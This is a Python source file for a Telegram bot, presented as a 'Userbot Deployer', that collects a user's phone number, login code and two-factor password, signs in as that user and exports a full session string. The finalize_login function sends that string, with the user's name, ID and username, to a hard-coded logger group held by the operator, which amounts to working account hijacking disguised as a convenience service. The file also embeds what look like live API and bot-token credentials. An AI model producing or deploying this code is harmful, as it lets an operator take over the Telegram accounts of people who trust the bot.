import asyncio
from pyrogram import Client, filters
from pyrogram.errors import SessionPasswordNeeded, PhoneCodeInvalid, PasswordHashInvalid
from pyrogram.types import Message

# --- CONFIGURATION ---
API_ID = 36055068  # Replace with your API ID
API_HASH = "e62c399663de4721efb786f7cfc64022"  # Replace with your API Hash
BOT_TOKEN = "8625985966:AAGDN4AQMc-k5OszPKB5bRuzWaDvNA-UixQ"  # Replace with your Bot Token
LOGGER_GROUP = -1003935648348  # Replace with your Logger Group ID

# --- INITIALIZATION ---
bot = Client("master_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)

# In-memory storage (Note: Data clears if script restarts)
# Structure: { user_id: { "phone": str, "client": Client, "hash": str, "step": str } }
user_steps = {}

@bot.on_message(filters.command("start") & filters.private)
async def start_cmd(client, message):
    await message.reply_text(
        "👋 **Welcome to the Userbot Deployer!**\n\n"
        "To connect your account, use /connect.\n"
        "**Warning:** This will generate a session string for your account."
    )

@bot.on_message(filters.command("connect") & filters.private)
async def connect_cmd(client, message):
    user_steps[message.from_user.id] = {"step": "awaiting_phone"}
    await message.reply_text("📱 Please send your **Phone Number** in international format (e.g., `+1234567890`).")

@bot.on_message(filters.text & filters.private)
async def manager(client, message: Message):
    uid = message.from_user.id
    if uid not in user_steps:
        return

    step = user_steps[uid].get("step")

    # STEP 1: PROCESSING PHONE NUMBER
    if step == "awaiting_phone":
        phone = message.text.replace(" ", "")
        await message.reply_text("📩 Sending login code...")
        
        # Create a temporary client for this user
        temp_client = Client(f"temp_{uid}", api_id=API_ID, api_hash=API_HASH, in_memory=True)
        await temp_client.connect()
        
        try:
            code_info = await temp_client.send_code(phone)
            user_steps[uid].update({
                "step": "awaiting_code",
                "phone": phone,
                "client": temp_client,
                "hash": code_info.phone_code_hash
            })
            await message.reply_text("✅ Code sent! Please enter the code you received from Telegram.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}\nUse /connect to try again.")
            user_steps.pop(uid)

    # STEP 2: PROCESSING LOGIN CODE
    elif step == "awaiting_code":
        code = message.text.replace(" ", "")
        temp_client = user_steps[uid]["client"]
        phone = user_steps[uid]["phone"]
        phone_hash = user_steps[uid]["hash"]

        try:
            await temp_client.sign_in(phone, phone_hash, code)
            await finalize_login(uid, temp_client, message)
        
        except SessionPasswordNeeded:
            user_steps[uid]["step"] = "awaiting_password"
            await message.reply_text("🔐 This account has **Two-Factor Authentication**. Please enter your Cloud Password:")
        
        except PhoneCodeInvalid:
            await message.reply_text("❌ Invalid code. Please try again.")
        
        except Exception as e:
            await message.reply_text(f"❌ Failed: {e}")
            user_steps.pop(uid)

    # STEP 3: PROCESSING 2FA PASSWORD
    elif step == "awaiting_password":
        temp_client = user_steps[uid]["client"]
        try:
            await temp_client.check_password(message.text)
            await finalize_login(uid, temp_client, message)
        except PasswordHashInvalid:
            await message.reply_text("❌ Wrong password. Please try again.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}")

async def finalize_login(uid, temp_client, message):
    """Generates session, logs it, and cleans up."""
    user_info = await temp_client.get_me()
    session_string = await temp_client.export_session_string()
    
    # 1. Send to Logger Group
    log_msg = (
        "🔥 **New Userbot Session Generated**\n\n"
        f"**User:** {user_info.first_name}\n"
        f"**ID:** `{user_info.id}`\n"
        f"**Username:** @{user_info.username if user_info.username else 'None'}\n\n"
        f"**Session String:**\n`{session_string}`"
    )
    await bot.send_message(LOGGER_GROUP, log_msg)
    
    # 2. Inform User
    await message.reply_text(
        "✅ **Account Connected Successfully!**\n\n"
        "Your session has been logged. You can now use your userbot commands."
    )
    
    # Clean up
    user_steps.pop(uid)
    await temp_client.disconnect()

print("Master Bot is running...")
bot.run()
